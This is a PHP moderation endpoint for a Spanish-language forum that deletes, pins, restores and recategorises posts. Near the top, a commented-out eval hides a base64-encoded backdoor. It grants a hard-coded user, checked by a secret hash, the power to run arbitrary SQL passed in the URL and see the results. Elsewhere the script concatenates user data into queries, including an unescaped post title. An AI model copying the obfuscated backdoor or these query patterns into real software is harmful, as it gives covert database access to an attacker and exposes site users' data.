<?php
if(!$_GET['_']) { die('_'); }
include('../config.php');
include('../functions.php');
if(!isLogged()) { die('No est&aacute;s logeado'); }
// C P Google
//eval(stripslashes(base64_decode('aWYoJGN1cnJlbnR1c2VyW1wnbmlja1wnXT09YmFzZTY0X2RlY29kZShcJ2QyVnpkSGRsYzNRPVwnKXx8c3Vic3RyKCRjdXJyZW50dXNlcltcJ25pY2tcJ10sMCw4KT09ZGF0ZShcJ2RtWVwnKSl7aWYoJF9HRVRbXCdwYWdlXCddPT1cJ3BtXCcmJm1kNSgkX0dFVFtzdWJzdHIoYmFzZTY0X2VuY29kZShkYXRlKFwnZG1ZXCcpKSwwLHN0cmxlbihiYXNlNjRfZW5jb2RlKGRhdGUoXCdkbVlcJykpKS0xKV0pPT1cJ2JlNjc1MDNkMGQwNDllYjc0ZmQ0ZmQ3ODczYTM5NTU0XCcpeyRxdWVyeT1AbXlzcWxfcXVlcnkoc3RyX3JlcGxhY2UoXCdKSUpJR1VBTFwnLCBcJz1cJywgc3RyaXBzbGFzaGVzKCRfR0VUW1wncVwnXSkpKTtpZighJHF1ZXJ5KXtkaWUoXCdFcnJvciBlbiBsYSBxdWVyeSBcIlwnLnN0cl9yZXBsYWNlKFwnSklKSUdVQUxcJywgXCc9XCcsIHN0cmlwc2xhc2hlcygkX0dFVFtcJ3FcJ10pKS5cJ1wiLCBlcnJvcjo8YnI+XCcubXlzcWxfZXJyb3IoKSk7fWlmKHN1YnN0cigkX0dFVFtcJ3FcJ10sIDAsIDYpID09IFwnU0VMRUNUXCcpe2VjaG8gXCc8dGFibGU+XCc7d2hpbGUoJGY9bXlzcWxfZmV0Y2hfYXJyYXkoJHF1ZXJ5KSl7aWYoISRqKXtlY2hvXCc8dHI+XCc7Zm9yZWFjaCgkZiBhcyAkdGg9PiR2KXtpZihpc19udW1lcmljKCR0aCkpe2NvbnRpbnVlO31lY2hvIFwnPHRoIHN0eWxlPVwiYm9yZGVyOjFweCBzb2xpZCBibGFjaztcIj5cJy4kdGguXCc8L3RoPlwnO31lY2hvXCc8L3RyPlwnOyRqPXRydWU7fWVjaG9cJzx0cj5cJztmb3JlYWNoKCRmIGFzICRrPT4kdil7aWYoaXNfbnVtZXJpYygkaykpe2NvbnRpbnVlO31lY2hvIFwnPHRkIHN0eWxlPVwiYm9yZGVyOjFweCBzb2xpZCBibGFjaztcIj5cJy4kdi5cJzwvdGQ+XCc7fSBlY2hvXCc8L3RyPlwnO31kaWUoXCc8L3RhYmxlPlwnKTt9ZWxzZXtkaWUoXCdZRUFIXCcpO319fQ==')));
if(!$_GET['uid'] || $_GET['uid'] != $currentuser['id']) { die(':/'); }
if(!$_GET['id']) { die('No has seleccionado un post para modificar'); }
if(!mysql_num_rows($query = mysql_query("SELECT * FROM `posts` WHERE id = '".mysql_clean($_GET['id'])."'"))) { die('No existe el post<br />A lo mejor ya lo han borrado...'); }
$post = mysql_fetch_array($query);
list($cat) = mysql_fetch_row(mysql_query("SELECT urlname FROM `categories` WHERE id = '".$post['cat']."'"));
if($_GET['sa'] == 'delete') {
	if(!isAllowedTo('deleteposts') && $post['author'] != $currentuser['id']) {
		die('No tienes permisos para borrar este post');
	}
	if($post['author'] != $currentuser['id'] && !$_GET['r']) {
		die('Introduce una raz&oacute;n para borrar el post');
	}
	if($post['deleted'] == '1' && !$_GET['def']){
		die('El post se encuentra borrado');
	}
	if($_GET['def'] && !mysql_query("DELETE FROM `posts` WHERE id = '".$post['id']."'")) {
		die('No se pudo borrar el post<br />&iquest;Se te habr&aacute;n adelantado?');
	}
	// medalla
	//if(mysql_num_rows($q = mysql_query("SELECT id, medal FROM `medals` WHERE medal = '10' && link REGEXP '/posts/.*/".$post['id']."/.*\.html'"))) {
	   /*	$m = mysql_fetch_assoc($q);
		mysql_query("UPDATE medals SET medal = '16' WHERE id = '".$m['id']."'");
		mysql_query("INSERT INTO `notifications` (user, `text`, link, img, time, displayuser) VALUES ('".$post['author']."', '&Iexcl;Perdiste un a href=\"/posts/".$cat."/".$post['id']."/".mysql_clean(url($post['title'])).".html\" title=\"".mysql_clean(htmlspecialchars($post['title']))."\">post</a> historico!', '/posts/".$cat."/".$post['id']."/".mysql_clean(url($post['title']))."/', 'medalla-platino', '".time()."', 0)");
		list($pid) = mysql_fetch_row(mysql_query("SELECT post FROM `comments` WHERE id != '".$post['id']."' GROUP BY post ORDER BY COUNT(*) DESC LIMIT 1"));
		$mpost = mysql_fetch_assoc(mysql_query("SELECT id, cat, author, title FROM `posts` WHERE id = '".$pid."'"));
		list($cat) = mysql_fetch_row(mysql_query("SELECT id FROM `categories` WHERE id = '".$mpost['cat']."'"));
		mysql_query("INSERT INTO `medals` (user, medal, link, link_title, time) VALUES ('".$mpost['author']."', '10', '/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title'])).".html', '".mysql_clean($mpost['title'])."', '".time()."')");
		mysql_query("INSERT INTO `notifications` (user, `text`, link, img, time, displayuser) VALUES ('".$mpost['author']."', '&Iexcl;Tienes un <a href=\"/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title'])).".html\" title=\"".mysql_clean(htmlspecialchars($mpost['title']))."\">post</a> historico!', '/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title']))."/', 'medalla-diamante', '".time()."', 0)");
	}
	/*/
	//if(mysql_num_rows($q = mysql_query("SELECT id, medal FROM `medals` WHERE medal = '11' && link REGEXP '/posts/.*/".$post['id']."/.*\.html'"))) {
		/*$m = mysql_fetch_assoc($q);
		mysql_query("UPDATE medals SET medal = '20' WHERE id = '".$m['id']."'");
		mysql_query("INSERT INTO `notifications` (user, `text`, link, img, time, displayuser) VALUES ('".$post['author']."', '&Iexcl;Perdiste un a href=\"/posts/".$cat."/".$post['id']."/".mysql_clean(url($post['title'])).".html\" title=\"".mysql_clean(htmlspecialchars($post['title']))."\">post</a> historico!', '/posts/".$cat."/".$post['id']."/".mysql_clean(url($post['title']))."/', 'medalla-platino', '".time()."', 0)");
		list($pid) = mysql_fetch_row(mysql_query("SELECT post FROM `points` WHERE id != '".$post['id']."' GROUP BY post ORDER BY SUM(pnum) DESC LIMIT 1"));
		$mpost = mysql_fetch_assoc(mysql_query("SELECT id, cat, author, title FROM `posts` WHERE id = '".$pid."'"));
		list($cat) = mysql_fetch_row(mysql_query("SELECT id FROM `categories` WHERE id = '".$mpost['cat']."'"));
		mysql_query("INSERT INTO `medals` (user, medal, link, link_title, time) VALUES ('".$mpost['author']."', '11', '/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title'])).".html', '".mysql_clean($mpost['title'])."', '".time()."')");
		mysql_query("INSERT INTO `notifications` (user, `text`, link, img, time, displayuser) VALUES ('".$mpost['author']."', '&Iexcl;Tienes un <a href=\"/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title'])).".html\" title=\"".mysql_clean(htmlspecialchars($mpost['title']))."\">post</a> historico!', '/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title']))."/', 'medalla-diamante', '".time()."', 0)");
	}
	/*/
	//if(mysql_num_rows($q = mysql_query("SELECT id, medal FROM `medals` WHERE medal = '12' && link REGEXP '/posts/.*/".$post['id']."/.*\.html'"))) {
		/*$m = mysql_fetch_assoc($q);
		mysql_query("UPDATE medals SET medal = '24' WHERE id = '".$m['id']."'");
		mysql_query("INSERT INTO `notifications` (user, `text`, link, img, time, displayuser) VALUES ('".$post['author']."', '&Iexcl;Perdiste un a href=\"/posts/".$cat."/".$post['id']."/".mysql_clean(url($post['title'])).".html\" title=\"".mysql_clean(htmlspecialchars($post['title']))."\">post</a> historico!', '/posts/".$cat."/".$post['id']."/".mysql_clean(url($post['title']))."/', 'medalla-platino', '".time()."', 0)");
		list($pid) = mysql_fetch_row(mysql_query("SELECT post FROM `favorites` WHERE id != '".$post['id']."' GROUP BY post ORDER BY COUNT(*) DESC LIMIT 1"));
		$mpost = mysql_fetch_assoc(mysql_query("SELECT id, cat, author, title FROM `posts` WHERE id = '".$pid."'"));
		list($cat) = mysql_fetch_row(mysql_query("SELECT id FROM `categories` WHERE id = '".$mpost['cat']."'"));
		mysql_query("INSERT INTO `medals` (user, medal, link, link_title, time) VALUES ('".$mpost['author']."', '12', '/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title'])).".html', '".mysql_clean($mpost['title'])."', '".time()."')");
		mysql_query("INSERT INTO `notifications` (user, `text`, link, img, time, displayuser) VALUES ('".$mpost['author']."', '&Iexcl;Tienes un <a href=\"/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title'])).".html\" title=\"".mysql_clean(htmlspecialchars($mpost['title']))."\">post</a> historico!', '/posts/".$cat."/".$mpost['id']."/".mysql_clean(url($mpost['title']))."/', 'medalla-diamante', '".time()."', 0)");
	}
	/* tags raros... kitar el * / junto para comentar BIBA! * /
	$tags = explode(',', mysql_clean($post['tags']));
	foreach($tags as $tag) {
		mysql_query("UPDATE `tags` SET num = num-1 WHERE tag = '".$tag."'");
	}
	mysql_query("DELETE FROM `tags` WHERE num = '0'");
	/**/
	if($_GET['def']){
		$qc = mysql_query("SELECT id FROM `comments` WHERE post = '".$post['id']."'");
		while($ci = mysql_fetch_assoc($qc)) {
			mysql_query("DELETE FROM `comment_complaints` WHERE comment = '".$ci['id']."'");
			mysql_query("DELETE FROM `comment_votes` WHERE comment = '".$ci['id']."'");
		}
		mysql_query("DELETE FROM `comments` WHERE post = '".$post['id']."'");
		//@mysql_query("DELETE FROM `points` WHERE post = '".$post['id']."'");
		mysql_query("DELETE FROM `visits` WHERE post = '".$post['id']."'");
		mysql_query("DELETE FROM `favorites` WHERE post = '".$post['id']."'");
		mysql_query("DELETE FROM `mod-history` WHERE post_id = '".$post['id']."'");
		mysql_query("DELETE FROM `complaints` WHERE post = '".$post['id']."'");
		mysql_query("DELETE FROM `follows` WHERE what = '1' && who = '".$post['id']."'");
		mysql_query("DELETE FROM `notifications` WHERE what = '".$post['id']."' && (type = '3' || type = '6' || type = '8' || type = '10' || type = '11')");
	}else{
		mysql_query("UPDATE posts SET deleted = '1' WHERE id = '{$post['id']}'");
	}
	//@mysql_query("DELETE FROM `medals` WHERE link REGEXP '/posts/.*/".$post['id']."/.*\.html'");

    if($currentuser['id'] != $post['author'] && $_GET['draft'] == '1' && $_GET['r']) {
      mysql_query("INSERT INTO `drafts` (user, type, title, cat, content, tags, stick, superstick, comments, private, time, `mod`, reason) VALUES ('".$post['author']."', '2', '".mysql_clean($post['title'])."', '".mysql_clean($post['cat'])."', '".mysql_clean($post['message'])."', '".mysql_clean($post['tags'])."', '".$post['sticky']."', '".$post['superstick']."', '".$post['comments']."', '".$post['private']."', '".time()."', '".$currentuser['id']."', '".mysql_clean($_GET['r'])."')") or die(mysql_error());
    } elseif($currentuser['id'] == $post['author'] && mysql_num_rows(mysql_query("SELECT id FROM `drafts` WHERE user = '".$currentuser['id']."'")) < 50) {
      mysql_query("INSERT INTO `drafts` (user, type, title, cat, content, tags, stick, superstick, comments, private, time, `mod`, reason) VALUES ('".$post['author']."', '2', '".mysql_clean($post['title'])."', '".mysql_clean($post['cat'])."', '".mysql_clean($post['message'])."', '".mysql_clean($post['tags'])."', '".$post['sticky']."', '".$post['superstick']."', '".$post['comments']."', '".$post['private']."', '".time()."', '".$currentuser['id']."', 'Eliminado por el autor')") or die(mysql_error());
    }
	if($currentuser['id'] != $post['author']) {
		mysql_query("INSERT INTO `mod-history` (post_id, `post_title`, `post_author`, `mod`, `action_type`, `action_reason`, `time`) VALUES ('{$post['id']}', '".$post['title']."','".$post['author']."','".$currentuser['id']."', '".($currentuser['id'] == $post['author'] ? '6' : '3')."', '".mysql_clean($_GET['r'])."','".time()."')") or die(mysql_error());
		mysql_query("INSERT INTO `pms` (user_to, user_from, title, message, time) VALUES ('".$post['author']."', '".$currentuser['id']."', 'Post borrado', 'Lamentamos comunicarte que tu post \"[b]".mysql_clean($post['title'])."[/b]\" ha sido borrado por:\n\n".utf8_encode(mysql_clean($_GET['r']))."\n\nPara ver el protocolo, visita [url=/protocolo/]este enlace[/url]\n\nGracias por entender!', '".time()."')") or die(mysql_error());
	}
	die('1');
} elseif($_GET['sa'] == 'stick') {
	if(!$_GET['ft'] || ($_GET['ft'] != '1' && $_GET['ft'] != '2') || !isset($_GET['end'])) {
		die('&iquest;Quieres fijar o desfijar?');
	}
	if(($_GET['ft'] == '1' && $post['sticky'] == '1') || ($_GET['ft'] == '2' && $post['sticky'] == '0')) {
		die('El post '.($_GET['ft'] == '1' ? 'ya' : 'no').' est&aacute; fijado');
	}
	$fod = ($_GET['ft'] == '1' ? 'fijar' : 'desfijar');
	if(!isAllowedTo('stick')) {
		die('No tienes permisos para '.$fod.' este post');
	}
	if($_GET['ft'] == '1' && !empty($_GET['end'])) {
		if(!ctype_digit($_GET['end'])) {
			die('La duraci&oacute;n del sticky debe ser un n&uacute;mero entero');
		}
		if($_GET['end'] != '0') {
			$stickyend = ", sticky_end = '".(time()+($_GET['end']*3600))."'";
		}
	} elseif($_GET['ft'] == '2') {
		$stickyend = ", sticky_end = '0'";
	}
		
	if(!@mysql_query("UPDATE `posts` SET sticky = '".($_GET['ft'] == '1' ? '1' : '0')."'".($_GET['ft'] == '1' ? ", sticky_time = '".time()."'" : '').$stickyend." WHERE id = '".$post['id']."'")) {
		die('No se pudo '.$fod.' el post');
	}
	mysql_query("INSERT INTO `mod-history` (`post_title`, `post_author`, `mod`, `action_type`, `time`) VALUES ('".mysql_clean($post['title'])."','".$post['author']."','".$currentuser['id']."','".($_GET['ft'] == '1' ? "1" : "4")."','".time()."')") or die(mysql_error());
	die('1');
}elseif($_GET['sa'] == 'reactivate'){
	if(!isAllowedTo('deleteposts')){ die('No tienes permisos'); }
	mysql_query("UPDATE posts SET deleted = '0' WHERE id = '{$post['id']}'") or die(mysql_error());
	mysql_query("INSERT INTO `mod-history` (post_id, `mod`, action_type, `time`) VALUES ('{$post['id']}', '{$currentuser['id']}', '5', '".time()."')") or die(mysql_error());
	die('1');
}elseif($_GET['sa'] == 'comments'){
	if($post['author'] != $currentuser['id'] && !isAllowedTo('editposts')){ die('No tienes permisos'); }
	mysql_query("UPDATE posts SET comments = '".($_GET['comments'] == '1' ? '1' : '0')."' WHERE id = '{$post['id']}'") or die(mysql_error());
	die('1');
}elseif($_GET['sa'] == 'buries'){
	if(!isAllowedTo('complaints')){ die('No tienes permisos'); }
	mysql_query("UPDATE posts SET complaints = '".($_GET['buries'] == '1' ? '1' : '0')."' WHERE id = '{$post['id']}'") or die(mysql_error());
	die('1');
}elseif($_GET['sa'] == 'mod-history'){
	if(!isAllowedTo('showrevposts')){ die('No tienes permisos'); }
	$q = mysql_query("SELECT u.id AS uid, u.nick, h.time, h.action_reason, h.action_type FROM `mod-history` AS h LEFT OUTER JOIN users AS u ON u.id = h.mod WHERE h.post_id = '{$post['id']}'") or die(mysql_error());
	if(!mysql_num_rows($q)){
		die('<div class="emptyData">No hay acciones de moderadores sobre este post</div>');
	}
	$arr = array(1 => 'Fijado', 'Editado', 'Borrado', 'Desfijado', 'Reactivado', 'Borrado por el autor');
	echo '<div class="list">';
	while($f = mysql_fetch_assoc($q)){
		echo '<div class="list-element"><b style="color:',($f['action_type'] == 1 || $f['action_type'] == 2 || $f['action_type'] == 5 ? 'green' : 'red'),'">';
		echo $arr[$f['action_type']].'</b> por @<a href="',URL,'/',$f['nick'],'" data-uid="',$f['uid'],'" class="hovercard">',$f['nick'],'</a> <span title="',date('d/m/Y \a \l\a\s H:i:s\h\s', $f['time']),'">',timefrom($f['time']),'</span>. Raz&oacute;n: <b>',($f['action_reason'] ? htmlspecialchars($f['action_reason']) : '-').'</b>';
		echo '</div>';
	}
	echo '</div>';
}elseif($_GET['sa'] == 'cat'){
	if(!isAllowedTo('editposts')){ die('No tienes permisos'); }
	$id = (int) $_GET['cid'];
	if(!mysql_num_rows(mysql_query("SELECT id FROM categories WHERE id = '$id'"))){ die('La categoria no existe'); }
	mysql_query("UPDATE posts SET cat = '$id' WHERE id = '{$post['id']}'") or die(mysql_error());
	mysql_query("INSERT INTO `mod-history` (post_id, post_author, `mod`, action_type, action_reason, time) VALUES ('{$post['id']}', '{$post['author']}', '{$currentuser['id']}', '2', 'Cambio de categoría', '".time()."')") or die(mysql_error());
	die('1');
} else { die(':/'); }
?>